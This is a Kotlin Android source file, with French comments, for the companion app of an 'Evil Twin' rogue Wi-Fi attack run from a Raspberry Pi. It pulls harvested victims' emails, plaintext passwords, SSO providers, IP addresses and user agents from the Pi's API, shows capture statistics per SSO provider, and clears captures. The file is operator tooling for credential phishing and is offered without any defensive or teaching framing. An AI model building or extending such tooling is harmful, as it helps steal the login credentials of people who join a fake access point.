package com.example.argos.api

import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.util.concurrent.TimeUnit

data class Credential(
    val timestamp: String,
    val email: String,
    val password: String,
    val ssoProvider: String,
    val ipAddress: String,
    val userAgent: String
)

data class CaptureStats(
    val total: Int,
    val bySso: Map<String, Int>,
    val lastCapture: String?
)

class CaptureAPIService {
    private val client = OkHttpClient.Builder()
        .connectTimeout(30, TimeUnit.SECONDS)
        .readTimeout(30, TimeUnit.SECONDS)
        .writeTimeout(30, TimeUnit.SECONDS)
        .build()
    
    // IP du Raspberry Pi (change selon le mode)
    private val baseUrl = "http://192.168.50.1:8080" // Mode Evil Twin
    private val devBaseUrl = "http://192.168.137.10:8080" // Mode dev
    
    // Essayer les deux URLs
    private fun getCurrentBaseUrl(): String {
        return baseUrl // Pour l'instant, on utilise l'URL Evil Twin
    }
    
    // Récupérer tous les credentials
    suspend fun getCredentials(): List<Credential> = withContext(Dispatchers.IO) {
        try {
            val currentUrl = getCurrentBaseUrl()
            val request = Request.Builder()
                .url("$currentUrl/api/credentials")
                .get()
                .build()
            
            val response = client.newCall(request).execute()
            
            if (!response.isSuccessful) {
                android.util.Log.e("CaptureAPI", "Erreur HTTP ${response.code}: ${response.message}")
                return@withContext emptyList()
            }
            
            val json = response.body?.string() ?: "[]"
            android.util.Log.d("CaptureAPI", "Credentials reçus: $json")
            
            val jsonArray = JSONArray(json)
            val credentials = mutableListOf<Credential>()
            
            for (i in 0 until jsonArray.length()) {
                val obj = jsonArray.getJSONObject(i)
                credentials.add(
                    Credential(
                        timestamp = obj.getString("timestamp"),
                        email = obj.getString("email"),
                        password = obj.getString("password"),
                        ssoProvider = obj.optString("sso_provider", "direct"),
                        ipAddress = obj.getString("ip_address"),
                        userAgent = obj.getString("user_agent")
                    )
                )
            }
            
            credentials
        } catch (e: Exception) {
            android.util.Log.e("CaptureAPI", "Erreur lors de la récupération des credentials", e)
            emptyList()
        }
    }
    
    // Récupérer les statistiques
    suspend fun getStats(): CaptureStats = withContext(Dispatchers.IO) {
        try {
            val currentUrl = getCurrentBaseUrl()
            val request = Request.Builder()
                .url("$currentUrl/api/stats")
                .get()
                .build()
            
            val response = client.newCall(request).execute()
            
            if (!response.isSuccessful) {
                android.util.Log.e("CaptureAPI", "Erreur HTTP ${response.code}: ${response.message}")
                return@withContext CaptureStats(0, emptyMap(), null)
            }
            
            val json = response.body?.string() ?: "{}"
            android.util.Log.d("CaptureAPI", "Stats reçues: $json")
            
            val obj = JSONObject(json)
            val bySsoObj = obj.optJSONObject("by_sso") ?: JSONObject()
            val bySsoMap = mutableMapOf<String, Int>()
            
            bySsoObj.keys().forEach { key ->
                bySsoMap[key] = bySsoObj.getInt(key)
            }
            
            CaptureStats(
                total = obj.getInt("total"),
                bySso = bySsoMap,
                lastCapture = obj.optString("last_capture", null)
            )
        } catch (e: Exception) {
            android.util.Log.e("CaptureAPI", "Erreur lors de la récupération des stats", e)
            CaptureStats(0, emptyMap(), null)
        }
    }
    
    // Effacer toutes les captures
    suspend fun clearCaptures(): Boolean = withContext(Dispatchers.IO) {
        try {
            val currentUrl = getCurrentBaseUrl()
            val request = Request.Builder()
                .url("$currentUrl/api/clear")
                .post(ByteArray(0).toRequestBody())
                .build()
            
            val response = client.newCall(request).execute()
            
            if (response.isSuccessful) {
                android.util.Log.d("CaptureAPI", "Captures effacées avec succès")
                true
            } else {
                android.util.Log.e("CaptureAPI", "Erreur lors de l'effacement: ${response.code}")
                false
            }
        } catch (e: Exception) {
            android.util.Log.e("CaptureAPI", "Erreur lors de l'effacement des captures", e)
            false
        }
    }
    
    // Vérifier la connexion
    suspend fun checkConnection(): Boolean = withContext(Dispatchers.IO) {
        try {
            // Essayer d'abord l'URL Evil Twin
            val evilTwinUrl = "$baseUrl/health"
            val request1 = Request.Builder()
                .url(evilTwinUrl)
                .get()
                .build()
            
            val response1 = client.newCall(request1).execute()
            if (response1.isSuccessful) {
                android.util.Log.d("CaptureAPI", "Connexion Evil Twin réussie")
                return@withContext true
            }
            
            // Si échec, essayer l'URL dev
            val devUrl = "$devBaseUrl/health"
            val request2 = Request.Builder()
                .url(devUrl)
                .get()
                .build()
            
            val response2 = client.newCall(request2).execute()
            if (response2.isSuccessful) {
                android.util.Log.d("CaptureAPI", "Connexion dev réussie")
                return@withContext true
            }
            
            android.util.Log.w("CaptureAPI", "Aucune connexion disponible")
            false
        } catch (e: Exception) {
            android.util.Log.e("CaptureAPI", "Erreur de connexion", e)
            false
        }
    }
}
